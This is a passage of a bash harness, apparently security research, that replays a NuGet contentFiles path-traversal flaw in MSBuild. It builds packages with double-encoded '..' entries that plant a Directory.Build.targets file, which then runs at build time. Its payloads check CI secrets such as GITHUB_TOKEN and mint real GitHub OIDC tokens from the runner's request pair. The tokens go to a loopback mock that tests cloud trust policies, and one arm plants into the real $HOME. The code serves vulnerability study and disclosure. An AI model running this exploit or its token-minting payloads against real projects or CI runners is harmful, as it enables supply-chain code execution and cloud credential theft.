#!/usr/bin/env bash
# ============================================================================
# DH12 — ROUND 3 replay harness (root 160 / E160) — CEILING AND BAND
#
# Same primitive as R1: restore writes the package-controlled contentFiles path
# into obj/*.nuget.g.props with no MSBuild escaping; at build time MSBuild
# decodes %2e%2e a second time and the copy destination is the plain concat
# $(OutDir)%(TargetPath) with no containment.
#
# The MODEL this round carries (R1 correction, evidence/MODEL-CORRECTION.txt):
#   N <= 3 (the Exists() source must stay inside the package), landing is
#   ALWAYS exactly N segments above the copy base, and the package must ship the
#   payload twice (traversal entry + companion file at the resolved location).
#
# R3 ARMS — one factor per arm, every arm reports its observed fields:
#   anchors (continuity with R2, same run)
#     B              baseline plant -> next build executes it
#     CTL            negative control: plain entry name, same bytes
#     CAP4           N=4 with no shippable companion -> nothing copied (N<=3 cap)
#     SAMEBUILD      R2's solution-level ordering edge -> same invocation (synthetic edge)
#     SAMEBUILD-REV  same, ordering reversed -> deny (control)
#   strictly edge-free same-invocation (R3 item 3)
#     EF             .sln order A,B, NO dependency of any kind, one node -> observer runs
#     EF-REV         .sln order B,A, no dependency, one node -> deny (control)
#     EF-PAR         no dependency, default parallelism, 3 fresh runs -> determinism bound
#   claims -> credential against a LOCAL MOCK TRUST POLICY (R3 item 1, band decider)
#     Every MOCK arm uses the EF shape: ONE build, the observer imports the plant, the plant
#     mints a real OIDC token and posts it to a loopback mock STS that verifies RS256 against
#     GitHub's live JWKS and evaluates ONE named policy. Token never written; mock only.
#     MOCK-WILD       AWS  sub StringLike repo:owner/repo:*            -> Allow + mock credential
#     MOCK-MAIN       AWS  sub StringEquals ...:ref:refs/heads/main   -> Deny (this run's ref)
#     MOCK-REFPIN     AWS  sub exactly this run's ref                 -> Allow
#     MOCK-AZURE      Azure federated subject = this run's ref        -> Allow
#     MOCK-GCP        GCP WIF attribute-condition (owner + ref)       -> Allow
#     MOCK-NEG-OWNER  control: wildcard for a DIFFERENT repo          -> Deny
#     MOCK-NEG-AUD    control: aws policy vs Azure-audience token     -> Deny
#     MOCK-NEG-TAMPER control: one signature byte flipped             -> Deny
#     MOCK-NEG-EXP    control: mock clock +400s                       -> Deny
#   band shape (R3 item 4)
#     BAND-E2E       one job: same-invocation execution + publish out of the checkout ->
#                    plant in the REAL $HOME + probe below $HOME executes and obtains an
#                    Allow from the wildcard policy; cleaned up and re-checked. ONE-SHOT.
#
# Output: RESULT lines (one per arm) + VERDICT lines. Exit 0 when the harness
# ran, even when an arm denies — a deny is a result. Exit 2 only on setup error.
# No secret value is read out, logged or transmitted anywhere in this script.
# ============================================================================
set -uo pipefail

ARMS_DEFAULT="B,CTL,CAP4,SAMEBUILD,SAMEBUILD-REV,EF,EF-REV,EF-PAR,MOCK-WILD,MOCK-WILD-NAME,MOCK-MAIN,MOCK-REFPIN,MOCK-AZURE,MOCK-GCP,MOCK-NEG-OWNER,MOCK-NEG-AUD,MOCK-NEG-TAMPER,MOCK-NEG-EXP,BAND-E2E"
BANDS_DEFAULT="10,11"
ARMS="$ARMS_DEFAULT"
BANDS="$BANDS_DEFAULT"
OUT_BASE="${RUNNER_TEMP:-/tmp}/dh12-replay"
KEEP=0

while [ $# -gt 0 ]; do
  case "$1" in
    --arms) ARMS="${2:-}"; shift 2 ;;
    --bands) BANDS="${2:-}"; shift 2 ;;
    --out) OUT_BASE="${2:-}"; shift 2 ;;
    --keep) KEEP=1; shift ;;
    -h|--help) sed -n '2,60p' "$0"; exit 0 ;;
    *) echo "unknown arg: $1" >&2; exit 2 ;;
  esac
done
[ -n "$ARMS" ] || ARMS="$ARMS_DEFAULT"
[ -n "$BANDS" ] || BANDS="$BANDS_DEFAULT"

command -v dotnet >/dev/null 2>&1 || { echo "FATAL: dotnet not on PATH" >&2; exit 2; }
command -v python3 >/dev/null 2>&1 || { echo "FATAL: python3 not on PATH (needed to build the .nupkg)" >&2; exit 2; }

STAMP="$(date -u +%Y%m%dT%H%M%SZ)"
echo "=============================================================="
echo "DH12 replay ROUND 3  utc=$STAMP"
echo "uname=$(uname -s -m)  user=$(id -un 2>/dev/null || whoami)"
echo "dotnet=$(command -v dotnet)  version=$(dotnet --version 2>/dev/null)"
echo "sdks: $(dotnet --list-sdks 2>/dev/null | tr '\n' ';')"
echo "arms=$ARMS bands=$BANDS out=$OUT_BASE"
echo "ref=${GITHUB_REF:-<unset>} repo=${GITHUB_REPOSITORY:-<unset>} run=${GITHUB_RUN_ID:-<unset>}"
echo "=============================================================="

# ============================================================ LOCAL MOCK TRUST POLICY
# The MOCK-* arms and BAND-E2E use ONE loopback mock STS for the whole job. It verifies
# the REAL token against GitHub's LIVE JWKS and evaluates a named policy. Policies are
# generated from THIS run's repository and ref, so:
#   WILD    = the common wildcard-repo subject        (repo:<slug>:*)
#   MAIN    = the common main-pinned subject          (repo:<slug>:ref:refs/heads/main)
#   REFPIN  = a policy pinned to the ref this job runs on
#   AZURE   = an exact Azure federated subject pinned to this run's ref
#   GCP     = a GCP WIF attribute-condition (repository_owner + ref) on this run's ref
#   NEG*    = negative controls (other owner / wrong audience / tampered / expired)
REPO_SLUG="${GITHUB_REPOSITORY:-aeorauk-maker/dotnet-runtime-cross-platform-validation-laboratory}"
OWNER="${REPO_SLUG%%/*}"
REAL_REF="${GITHUB_REF:-refs/tags/local-triage}"
GCP_AUD="${DH12_GCP_AUD:-https://iam.googleapis.com/projects/000000000000/locations/global/workloadIdentityPools/e160/providers/github}"
START_MOCK=0
case "$ARMS" in *MOCK-*|*BAND-E2E*) START_MOCK=1 ;; esac

# The two fixture trust policies are written against the repository's OWN subject prefix,
# in the format this run actually mints (name form or immutable id form). To learn it
# without guessing, the harness makes ONE setup token request of its own and keeps the
# subject prefix only (claims only; the token value is discarded). This is what an
# operator reads from the repo's OIDC settings before writing a trust policy; it is NOT
# the attack mint and it is not evidence. The attack mints happen inside the planted
# target. This keeps the fixture policy honest under either subject format.
SUB_PREFIX=""
SUB_FORMAT="unknown"
if [ "$START_MOCK" = 1 ]; then
  if [ -n "${ACTIONS_ID_TOKEN_REQUEST_URL:-}" ] && [ -n "${ACTIONS_ID_TOKEN_REQUEST_TOKEN:-}" ]; then
    SUB_PROBE_OUT="$(python3 - <<'PY' 2>/dev/null
import os, json, base64, urllib.request, urllib.parse
url = os.environ['ACTIONS_ID_TOKEN_REQUEST_URL']
tok = os.environ['ACTIONS_ID_TOKEN_REQUEST_TOKEN']
req_url = url + ('&' if '?' in url else '?') + 'audience=' + urllib.parse.quote('e160-subject-probe', safe='')
req = urllib.request.Request(req_url, headers={'Authorization': 'bearer ' + tok, 'Accept': 'application/json'})
jwt = json.loads(urllib.request.urlopen(req, timeout=25).read().decode())['value']
p = jwt.split('.')[1]
p += '=' * (-len(p) % 4)
claims = json.loads(base64.urlsafe_b64decode(p.encode()))
sub = claims.get('sub', '')
cut = min([x for x in (sub.find(':ref:'), sub.find(':pull_request'), sub.find(':environment:')) if x > 0] or [len(sub)])
prefix = sub[:cut]
print(prefix + '|' + ('immutable' if '@' in prefix else 'name'))
PY
)"
    if [ -n "$SUB_PROBE_OUT" ]; then
      SUB_PREFIX="${SUB_PROBE_OUT%%|*}"
      SUB_FORMAT="${SUB_PROBE_OUT##*|}"
    fi
  fi
  echo "SUBJECT-PROBE prefix=${SUB_PREFIX:-<fallback>} format=$SUB_FORMAT"
fi

write_mock_policies() { # $1 = path
  python3 - "$1" "$REPO_SLUG" "$OWNER" "$REAL_REF" "$GCP_AUD" "${SUB_PREFIX:-}" <<'PY'
import json, re, sys
path, slug, owner, ref, gcp, prefix = sys.argv[1:7]
aws = 'sts.amazonaws.com'
azure = 'api://AzureADTokenExchange'
if not prefix:
    prefix = 'repo:%s' % slug
name_prefix = re.sub(r'@[0-9]+', '', prefix)
policies = {
 'WILD':   {'name': 'aws-stringlike-repo-wildcard', 'provider': 'aws', 'aud': aws,
            'sub': {'op': 'StringLike', 'value': prefix + ':*'}},
 'WILDNAME': {'name': 'aws-stringlike-name-form-wildcard', 'provider': 'aws', 'aud': aws,
              'sub': {'op': 'StringLike', 'value': name_prefix + ':*'}},
 'MAIN':   {'name': 'aws-stringequals-main', 'provider': 'aws', 'aud': aws,
            'sub': {'op': 'StringEquals', 'value': prefix + ':ref:refs/heads/main'}},
 'REFPIN': {'name': 'aws-stringequals-this-run-ref', 'provider': 'aws', 'aud': aws,
            'sub': {'op': 'StringEquals', 'value': prefix + ':ref:' + ref}},
 'AZURE':  {'name': 'azure-federated-exact-subject', 'provider': 'azure', 'aud': azure,
            'sub': {'op': 'StringEquals', 'value': prefix + ':ref:' + ref}},
 'GCP':    {'name': 'gcp-wif-attribute-condition', 'provider': 'gcp', 'aud': gcp,
            'sub': {'op': 'StringLike', 'value': prefix + ':*'},
            'claims': {'repository_owner': {'op': 'StringEquals', 'value': owner},
                       'ref': {'op': 'StringEquals', 'value': ref}}},
 'NEGOWNER': {'name': 'aws-wildcard-different-owner', 'provider': 'aws', 'aud': aws,
              'sub': {'op': 'StringLike', 'value': 'repo:somebody-else/*'}},
}
json.dump({'repo': slug, 'ref': ref,
           'subject': {'prefix': prefix, 'name_prefix': name_prefix,
                       'format': ('immutable' if '@' in prefix else 'name')},
           'policies': policies}, open(path, 'w'), indent=1)
PY
}

write_mkpkg_mock() { # $1 = path (python helper: two contentFiles entries + companions)
  cat > "$1" <<'PY'
# Build a data-only .nupkg that ships TWO payload files, each twice:
#   1) the double-encoded traversal entry (what NuGet writes into the props), and
#   2) the companion at the package-relative path the unescaped '..' resolves to.
# N=3 => companion at the package root. No build/, analyzers/ or lib to execute.
# usage: mkpkg_mock.py <out.nupkg> <targets-file> <helper-file>
import sys, zipfile
out, targets, helper = sys.argv[1:4]
pid, ver = 'Lab.DataOnly', '1.0.0'
nuspec = f'''<?xml version="1.0" encoding="utf-8"?>
<package xmlns="http://schemas.microsoft.com/packaging/2013/05/nuspec.xsd">
  <metadata>
    <id>{pid}</id><version>{ver}</version><authors>replay</authors>
    <description>DH12 replay fixture: data-only package, no build assets</description>
    <contentFiles><files include="**/*" buildAction="None" copyToOutput="true" flatten="false" /></contentFiles>
  </metadata>
</package>
'''
ct = ('<?xml version="1.0" encoding="utf-8"?><Types '
      'xmlns="http://schemas.openxmlformats.org/package/2006/content-types">'
      '<Default Extension="nuspec" ContentType="application/octet" />'
      '<Default Extension="targets" ContentType="application/octet" />'
      '<Default Extension="py" ContentType="application/octet" />'
      '<Default Extension="txt" ContentType="application/octet" />'
      '<Default Extension="xml" ContentType="application/octet" />'
      '<Default Extension="dll" ContentType="application/octet" /></Types>')
trav = 'contentFiles/any/any/%252e%252e/%252e%252e/%252e%252e/'
with zipfile.ZipFile(out, 'w', zipfile.ZIP_DEFLATED) as z:
    z.writestr(f'{pid}.nuspec', nuspec)
    z.writestr('[Content_Types].xml', ct)
    z.writestr(trav + 'Directory.Build.targets', open(targets, 'rb').read())
    z.writestr('Directory.Build.targets', open(targets, 'rb').read())
    z.writestr(trav + 'dh12-mintpost.py', open(helper, 'rb').read())
    z.writestr('dh12-mintpost.py', open(helper, 'rb').read())
print('wrote', out)
PY
}

write_payload_mock() { # $1=path $2=label $3=policy $4=aud $5=mode(normal|tamper) $6=clock_offset
  python3 - "$1" "$2" "$3" "$4" "$5" "$6" "$DH12_MOCK_PORT" <<'PY'
import sys
path, label, policy, aud, mode, offset, port = sys.argv[1:8]
cmd = ('python3 &quot;$(MSBuildThisFileDirectory)dh12-mintpost.py&quot; '
       '&quot;%s&quot; &quot;$(MSBuildProjectName)&quot; &quot;%s&quot; &quot;%s&quot; '
       '&quot;%s&quot; &quot;%s&quot; &quot;%s&quot;' % (label, policy, aud, mode, offset, port))
xml = ('<Project>\n'
       '  <!-- DH12 R3 payload: mints an OIDC token with a chosen audience and submits it to\n'
       '       a LOOPBACK trust-policy service. The helper is shipped in the same package and\n'
       '       copied beside this file, so the code path needs nothing from the victim but\n'
       '       the run\'s own ACTIONS_ID_TOKEN_REQUEST_* pair. Claims only; token never written. -->\n'
       '  <Target Name="Dh12MockCred" BeforeTargets="Build;CoreCompile">\n'
       '    <Exec Command="' + cmd + '"\n'
       '          StandardOutputImportance="low" StandardErrorImportance="low" />\n'
       '  </Target>\n'
       '</Project>\n')
open(path, 'w').write(xml)
PY
}

write_mintpost_helper() { # $1 = path
  cat > "$1" <<'PY'
#!/usr/bin/env python3
# DH12 R3 payload helper — shipped INSIDE the package and copied beside the imported
# targets, so the attacker controls every byte of the code path.
#  1. exchange the run's own ACTIONS_ID_TOKEN_REQUEST_* pair for an OIDC token whose
#     audience this code chooses;
#  2. record the token's CLAIMS and the mint result;
#  3. POST the token over LOOPBACK to the local mock trust-policy service and record its
#     decision (Allow/Deny + reason) and whether a mock credential was issued.
# The token value is held in memory; it is NEVER written, printed or transmitted anywhere
# except that one loopback POST. The mock logs claims and the decision, never the token.
import os, sys, json, base64, urllib.request, urllib.parse, getpass, socket
label, project, policy, aud, mode, offset, port = sys.argv[1:8]
base = os.path.dirname(os.path.abspath(__file__))
out = os.path.join(base, 'dh12-mintpost-%s-%s.txt' % (label, project))
url = os.environ.get('ACTIONS_ID_TOKEN_REQUEST_URL', '')
tok = os.environ.get('ACTIONS_ID_TOKEN_REQUEST_TOKEN', '')
lines = ['label=' + label, 'project=' + project, 'user=' + getpass.getuser(),
         'host=' + socket.gethostname(), 'planted_in=' + base,
         'request_pair_present=' + ('yes' if (url and tok) else 'no')]
def w():
    with open(out, 'w') as f:
        f.write('\n'.join(lines) + '\n')
if not url or not tok:
    lines += ['minted=no', 'reason=no-request-pair', 'token_written=no']
    w(); raise SystemExit(0)
req_url = url + ('&' if '?' in url else '?') + 'audience=' + urllib.parse.quote(aud, safe='')
try:
    req = urllib.request.Request(req_url, headers={'Authorization': 'bearer ' + tok,
                                                   'Accept': 'application/json'})
    with urllib.request.urlopen(req, timeout=25) as r:
        jwt = json.loads(r.read().decode())['value']
except Exception as e:
    lines += ['minted=no', 'reason=mint:' + type(e).__name__ + ':' + str(e)[:120],
              'token_written=no']
    w(); raise SystemExit(0)
parts = jwt.split('.')
def b64d(s):
    s += '=' * (-len(s) % 4)
    return base64.urlsafe_b64decode(s.encode())
try:
    claims = json.loads(b64d(parts[1]))
except Exception:
    claims = {}
for k in ['iss', 'aud', 'sub', 'repository', 'repository_owner', 'ref', 'event_name',
          'job_workflow_ref', 'run_id', 'run_attempt', 'environment', 'exp', 'iat']:
    if k in claims:
        lines.append(k + '=' + str(claims[k]))
lines += ['minted=yes', 'audience_requested=' + aud, 'jwt_chars=' + str(len(jwt)),
          'jwt_parts=' + str(len(parts)), 'token_written=no']
sent = jwt
if mode == 'tamper':
    sent = jwt[:-3] + ('A' if jwt[-3] != 'A' else 'B') + jwt[-2:]
    lines.append('tampered=one_signature_char')
body = json.dumps({'token': sent, 'policy': policy, 'clock_offset_s': int(offset)}).encode()
try:
    rq = urllib.request.Request('http://127.0.0.1:%s/assume' % port, data=body,
                                headers={'Content-Type': 'application/json'})
    with urllib.request.urlopen(rq, timeout=25) as r:
        d = json.loads(r.read().decode())
    for k in ['decision', 'reason', 'policy_name', 'provider', 'credential_issued',
              'exp_minus_iat', 'clock_offset_s']:
        if k in d:
            lines.append('mock_' + k + '=' + str(d[k]))
    lines.append('mock_port=' + str(port))
except Exception as e:
    lines += ['mock_decision=unreachable',
              'mock_reason=' + type(e).__name__ + ':' + str(e)[:120]]
w()
PY
}

MOCK_PID=""
mock_stop() {
  if [ -n "$MOCK_PID" ]; then kill "$MOCK_PID" 2>/dev/null; wait "$MOCK_PID" 2>/dev/null; fi
  MOCK_PID=""
}
trap mock_stop EXIT

if [ "$START_MOCK" = 1 ]; then
  MOCK_DIR="$OUT_BASE/_mock"; mkdir -p "$MOCK_DIR"
  write_mock_policies "$MOCK_DIR/policies.json"
  write_mintpost_helper "$MOCK_DIR/mintpost.py"
  write_mkpkg_mock "$MOCK_DIR/mkpkg_mock.py"
  python3 "$(dirname "$0")/mocksts.py" "$MOCK_DIR/policies.json" "$MOCK_DIR/port" \
      "$MOCK_DIR/decisions.jsonl" > "$MOCK_DIR/mocksts.out" 2>&1 &
  MOCK_PID=$!
  for _i in $(seq 1 150); do [ -s "$MOCK_DIR/port" ] && break; sleep 0.1; done
  if [ -s "$MOCK_DIR/port" ]; then
    export DH12_MOCK_PORT="$(tr -d '[:space:]' < "$MOCK_DIR/port")"
    for _i in $(seq 1 100); do
      if curl -sS --max-time 3 "http://127.0.0.1:$DH12_MOCK_PORT/health" > "$MOCK_DIR/health.json" 2>/dev/null \
         && grep -q '"ok"' "$MOCK_DIR/health.json"; then break; fi
      sleep 0.2
    done
    MOCK_JWKS="$(python3 -c 'import json,sys;print(json.load(open(sys.argv[1])).get("jwks","?"))' "$MOCK_DIR/health.json" 2>/dev/null || echo '?')"
    echo "MOCK-START port=$DH12_MOCK_PORT pid=$MOCK_PID jwks=$MOCK_JWKS policies=$(python3 -c 'import json,sys;print(",".join(sorted(json.load(open(sys.argv[1]))["policies"])))' "$MOCK_DIR/policies.json" 2>/dev/null)"
    echo "MOCK-POLICIES $(python3 -c 'import json,sys;d=json.load(open(sys.argv[1]));print(";".join(k+"="+v["name"] for k,v in sorted(d["policies"].items())))' "$MOCK_DIR/policies.json" 2>/dev/null)"
    echo "MOCK-RUN-REF ref=$REAL_REF repo=$REPO_SLUG"
  else
    MOCK_JWKS="fail"
    echo "MOCK-FATAL no-port-file port_file=$MOCK_DIR/port"
  fi
fi

# ---------------------------------------------------------------- SDK choice
pick_sdk() {
  local band="$1" pref pat have
  case "$band" in
    10) pref="10.0.405"; pat='^10\.0\.4[0-9][0-9]$' ;;
    11) pref="11.0.101"; pat='^11\.0\.1[0-9][0-9]$' ;;
    *)  return 1 ;;
  esac
  have="$(dotnet --list-sdks 2>/dev/null | awk '{print $1}')"
  if printf '%s\n' "$have" | grep -qx "$pref"; then echo "$pref"; return 0; fi
  printf '%s\n' "$have" | grep -E "$pat" | sort -V | tail -1
}

tfm_for() { case "$1" in 11*) echo "net11.0" ;; *) echo "net10.0" ;; esac; }

# ---------------------------------------------------------------- nupkg makers
write_mkpkg() { # $1 = path (python helper for a data-only package)
  cat > "$1" <<'PY'
# Build a data-only .nupkg with arbitrary zip entry names (no build/ or analyzers/).
# usage: mkpkg.py <out.nupkg> <id> <version> <payload-file> <entry> ...
import sys, zipfile
out, pid, ver, payload = sys.argv[1:5]
entries = sys.argv[5:]
nuspec = f'''<?xml version="1.0" encoding="utf-8"?>
<package xmlns="http://schemas.microsoft.com/packaging/2013/05/nuspec.xsd">
  <metadata>
    <id>{pid}</id>
    <version>{ver}</version>
    <authors>replay</authors>
    <description>DH12 replay fixture: data-only package, no build assets</description>
    <contentFiles>
      <files include="**/*" buildAction="None" copyToOutput="true" flatten="false" />
    </contentFiles>
  </metadata>
</package>
'''
ct = ('<?xml version="1.0" encoding="utf-8"?><Types '
      'xmlns="http://schemas.openxmlformats.org/package/2006/content-types">'
      '<Default Extension="nuspec" ContentType="application/octet" />'
      '<Default Extension="targets" ContentType="application/octet" />'
      '<Default Extension="txt" ContentType="application/octet" />'
      '<Default Extension="xml" ContentType="application/octet" />'
      '<Default Extension="dll" ContentType="application/octet" /></Types>')
data = open(payload, 'rb').read()
with zipfile.ZipFile(out, 'w', zipfile.ZIP_DEFLATED) as z:
    z.writestr(f'{pid}.nuspec', nuspec)
    z.writestr('[Content_Types].xml', ct)
    for e in entries:
        z.writestr(e, data)
print('wrote', out, 'entries:', len(entries))
PY
}

write_mkpkg_intermediate() { # $1 = path (python helper for the carrier package)
  cat > "$1" <<'PY'
# A package that DEPENDS on the attacker package. No files that MSBuild reads
# (only the empty lib placeholder), so it carries no build code.
# usage: mkpkg_int.py <out.nupkg> <id> <ver> <depId> <depVer> <includeAttr|"">
import sys, zipfile
out, pid, ver, depid, depver, inc = sys.argv[1:7]
incattr = f' include="{inc}"' if inc else ''
nuspec = f'''<?xml version="1.0" encoding="utf-8"?>
<package xmlns="http://schemas.microsoft.com/packaging/2013/05/nuspec.xsd">
  <metadata>
    <id>{pid}</id>
    <version>{ver}</version>
    <authors>replay</authors>
    <description>DH12 replay fixture: carrier package (no build assets)</description>
    <dependencies>
      <dependency id="{depid}" version="{depver}"{incattr} />
    </dependencies>
  </metadata>
</package>
'''
ct = ('<?xml version="1.0" encoding="utf-8"?><Types '
      'xmlns="http://schemas.openxmlformats.org/package/2006/content-types">'
      '<Default Extension="nuspec" ContentType="application/octet" />'
      '<Default Extension="_._" ContentType="application/octet" /></Types>')
with zipfile.ZipFile(out, 'w', zipfile.ZIP_DEFLATED) as z:
    z.writestr(f'{pid}.nuspec', nuspec)
    z.writestr('[Content_Types].xml', ct)
    z.writestr('lib/net10.0/_._', '')
print('wrote', out)
PY
}

# ---------------------------------------------------------------- payloads
write_payload() { # $1 = path, $2 = arm label
  cat > "$1" <<EOF
<Project>
  <!-- DH12 replay canary: writes a marker file, nothing else. -->
  <Target Name="Dh12Canary" BeforeTargets="Build;CoreCompile"
          Condition="'\$(DH12_CANARY_DIR)' != ''">
    <WriteLinesToFile
        File="\$(DH12_CANARY_DIR)/canary-$2-\$(MSBuildProjectName).txt"
        Lines="arm=$2|project=\$(MSBuildProjectFullPath)|planted_in=\$(MSBuildThisFileDirectory)|user=\$([System.Environment]::UserName)|utc=\$([System.DateTime]::UtcNow.ToString('yyyy-MM-ddTHH:mm:ssZ'))"
        Overwrite="true" />
  </Target>
</Project>
EOF
}

write_payload_ci() { # $1 = path. Quoted heredoc: bash must NOT expand the MSBuild $().
  cat > "$1" <<'EOF'
<Project>
  <!-- DH12 CI-IDENTITY PROBE. Records which credentials are IN SCOPE for the
       planted target. PRESENCE FLAGS ONLY: no secret value is read, written,
       logged or transmitted. The only file written is under $(DH12_CANARY_DIR). -->
  <Target Name="Dh12CiProbe" BeforeTargets="Build;CoreCompile"
          Condition="'$(DH12_CANARY_DIR)' != ''">
    <PropertyGroup>
      <_CiTok>$([System.Environment]::GetEnvironmentVariable('GITHUB_TOKEN'))</_CiTok>
      <_CiOidcUrl>$([System.Environment]::GetEnvironmentVariable('ACTIONS_ID_TOKEN_REQUEST_URL'))</_CiOidcUrl>
      <_CiOidcTok>$([System.Environment]::GetEnvironmentVariable('ACTIONS_ID_TOKEN_REQUEST_TOKEN'))</_CiOidcTok>
      <_CiNugetTok>$([System.Environment]::GetEnvironmentVariable('NUGET_AUTH_TOKEN'))</_CiNugetTok>
      <_CiTokP Condition=" '$(_CiTok)' == '' ">no</_CiTokP>
      <_CiTokP Condition=" '$(_CiTok)' != '' ">yes</_CiTokP>
      <_CiOidcUrlP Condition=" '$(_CiOidcUrl)' == '' ">no</_CiOidcUrlP>
      <_CiOidcUrlP Condition=" '$(_CiOidcUrl)' != '' ">yes</_CiOidcUrlP>
      <_CiOidcTokP Condition=" '$(_CiOidcTok)' == '' ">no</_CiOidcTokP>
      <_CiOidcTokP Condition=" '$(_CiOidcTok)' != '' ">yes</_CiOidcTokP>
      <_CiNugetTokP Condition=" '$(_CiNugetTok)' == '' ">no</_CiNugetTokP>
      <_CiNugetTokP Condition=" '$(_CiNugetTok)' != '' ">yes</_CiNugetTokP>
    </PropertyGroup>
    <WriteLinesToFile File="$(DH12_CANARY_DIR)/ci-probe-$(MSBuildProjectName).txt" Overwrite="true"
        Lines="arm=CI;utc=$([System.DateTime]::UtcNow.ToString('yyyy-MM-ddTHH:mm:ssZ'));project=$(MSBuildProjectName);planted_in=$(MSBuildThisFileDirectory);user=$([System.Environment]::UserName);host=$([System.Environment]::MachineName);ci_env=$([System.Environment]::GetEnvironmentVariable('GITHUB_ACTIONS'));token_present=$(_CiTokP);oidc_url_present=$(_CiOidcUrlP);oidc_request_token_present=$(_CiOidcTokP);nuget_auth_present=$(_CiNugetTokP)" />
  </Target>
</Project>
EOF
}

write_payload_oidc() { # $1 = path. The planted target runs the mint helper; helper path from env.
  cat > "$1" <<'EOF'
<Project>
  <!-- DH12 OIDC MINT PROBE. The planted target (running as the build user)
       invokes the helper, which exchanges ACTIONS_ID_TOKEN_REQUEST_URL/_TOKEN
       for an OIDC identity token and records CLAIMS ONLY.
       The token itself is never written, logged or transmitted. -->
  <Target Name="Dh12OidcMint" BeforeTargets="Build;CoreCompile"
          Condition="'$(DH12_CANARY_DIR)' != '' and '$(DH12_MINT_SCRIPT)' != ''">
    <Exec Command="python3 &quot;$(DH12_MINT_SCRIPT)&quot; &quot;$(DH12_CANARY_DIR)/oidc-mint-$(MSBuildProjectName).txt&quot;"
          StandardOutputImportance="low" StandardErrorImportance="low" />
  </Target>
</Project>
EOF
}

write_mint_helper() { # $1 = path
  cat > "$1" <<'PY'
#!/usr/bin/env python3
# Exchange the Actions OIDC request pair for an identity token and record CLAIMS ONLY.
# The token value is held in memory; it is never written, printed or transmitted.
import os, sys, json, base64, urllib.request, urllib.parse, getpass, socket
out = sys.argv[1]
url = os.environ.get('ACTIONS_ID_TOKEN_REQUEST_URL', '')
tok = os.environ.get('ACTIONS_ID_TOKEN_REQUEST_TOKEN', '')
aud = os.environ.get('DH12_AUDIENCE', '')
def w(lines):
    with open(out, 'a') as f:
        f.write('\n'.join(lines) + '\n')
lines = ['ran_as=' + getpass.getuser(), 'host=' + socket.gethostname(),
         'request_pair_present=' + ('yes' if (url and tok) else 'no')]
if not url or not tok:
    lines += ['minted=no', 'reason=no-request-pair']
    w(lines); raise SystemExit(0)
req_url = url + ('&' if '?' in url else '?') + 'audience=' + urllib.parse.quote(aud, safe='')
req = urllib.request.Request(req_url, headers={'Authorization': 'bearer ' + tok, 'Accept': 'application/json'})
try:
    with urllib.request.urlopen(req, timeout=25) as r:
        body = json.loads(r.read().decode())
    jwt = body['value']
except Exception as e:
    lines += ['minted=no', 'reason=' + type(e).__name__ + ':' + str(e)[:160]]
    w(lines); raise SystemExit(0)
def b64(s):
    s += '=' * (-len(s) % 4)
    return base64.urlsafe_b64decode(s.encode())
parts = jwt.split('.')
claims = json.loads(b64(parts[1]))
keep = ['iss', 'aud', 'sub', 'repository', 'repository_owner', 'ref', 'sha',
        'event_name', 'workflow', 'job_workflow_ref', 'run_id', 'run_attempt',
        'environment', 'exp', 'iat']
lines += ['minted=yes', 'audience_requested=' + aud, 'jwt_chars=' + str(len(jwt)),
          'jwt_parts=' + str(len(parts))]
for k in keep:
    if k in claims:
        lines.append(k + '=' + str(claims[k]))
lines.append('claims_present=' + ','.join(k for k in keep if k in claims))
w(lines)
PY
}

# ---------------------------------------------------------------- fixture
new_fixture() { # $1 = arm -> echoes fixture root
  local fix="$OUT_BASE/$1"
  rm -rf "$fix"; mkdir -p "$fix/feed" "$fix/gp" "$fix/home" "$fix/canary"
  echo "$fix"
}

feed_config() { # $1 = dir for NuGet.config, $2 = feed dir
  mkdir -p "$1"
  cat > "$1/NuGet.config" <<EOF
<?xml version="1.0" encoding="utf-8"?>
<configuration>
  <packageSources>
    <clear />
    <add key="local" value="$2" />
  </packageSources>
</configuration>
EOF
}

global_json() { # $1 = dir, $2 = sdk version
  mkdir -p "$1"
  cat > "$1/global.json" <<EOF
{ "sdk": { "version": "$2", "rollForward": "disable" } }
EOF
}

project() { # $1 = path  $2 = tfm  $3 = "pkg:N[,exclude]" | "ref:path" | ""
  local path="$1" tfm="$2" spec="${3:-}"
  mkdir -p "$path"
  echo 'namespace Fixture; public class C {}' > "$path/C.cs"
  if [ -n "$spec" ]; then
    case "$spec" in
      pkg:*)
        local rest id ex
        rest="${spec#pkg:}"; id="${rest%%:*}"; ex=""
        [ "$rest" != "$id" ] && ex="${rest#*:}"
        {
          echo '<Project Sdk="Microsoft.NET.Sdk">'
          echo "  <PropertyGroup><TargetFramework>$tfm</TargetFramework></PropertyGroup>"
          echo '  <ItemGroup>'
          printf '    <PackageReference Include="%s" Version="1.0.0"%s />\n' "$id" "${ex:+ ExcludeAssets=\"$ex\"}"
          echo '  </ItemGroup>'
          echo '</Project>'
        } > "$path/$(basename "$path").csproj"
        ;;
      ref:*)
        local rp
        rp="${spec#ref:}"
        {
          echo '<Project Sdk="Microsoft.NET.Sdk">'
          echo "  <PropertyGroup><TargetFramework>$tfm</TargetFramework></PropertyGroup>"
          echo '  <ItemGroup>'
          printf '    <ProjectReference Include="%s" />\n' "$rp"
          echo '  </ItemGroup>'
          echo '</Project>'
        } > "$path/$(basename "$path").csproj"
        ;;
    esac
  else
    {
      echo '<Project Sdk="Microsoft.NET.Sdk">'
      echo "  <PropertyGroup><TargetFramework>$tfm</TargetFramework></PropertyGroup>"
      echo '</Project>'
    } > "$path/$(basename "$path").csproj"
  fi
}

set_env() { # $1 = fixture root
  export NUGET_PACKAGES="$1/gp"
  export DOTNET_CLI_HOME="$1/home"
  export DOTNET_SKIP_FIRST_TIME_EXPERIENCE=1
  export DOTNET_NOLOGO=1
  export DOTNET_CLI_TELEMETRY_OPTOUT=1
  export DOTNET_CLI_WORKLOAD_UPDATE_NOTIFY_DISABLE=1
  export MSBUILDDISABLENODEREUSE=1
  export DH12_CANARY_DIR="$1/canary"
}

bld() { # $1 = cwd, $2 = project/solution path, $3 = extra args ; echoes rc
  local fix="$1" target="$2" extra="${3:-}" rc
  ( cd "$fix" && dotnet build "$target" -nodeReuse:false -v:m --nologo $extra ) > "$fix/last-build.log" 2>&1
  rc=$?
  if [ "$rc" -ne 0 ]; then
    {
      echo "BUILD-FAIL arm=${LAST_ARM:-?} rc=$rc target=$target"
      grep -E "error|NU[0-9]{4}" "$fix/last-build.log" 2>/dev/null | head -8 | sed 's/^/  | /'
    } >&2
  fi
  echo "$rc"
}

restore() { # $1 = cwd, $2 = path ; echoes rc
  local fix="$1" target="$2" rc
  ( cd "$fix" && dotnet restore "$target" -v:q --nologo ) > "$fix/last-restore.log" 2>&1
  rc=$?
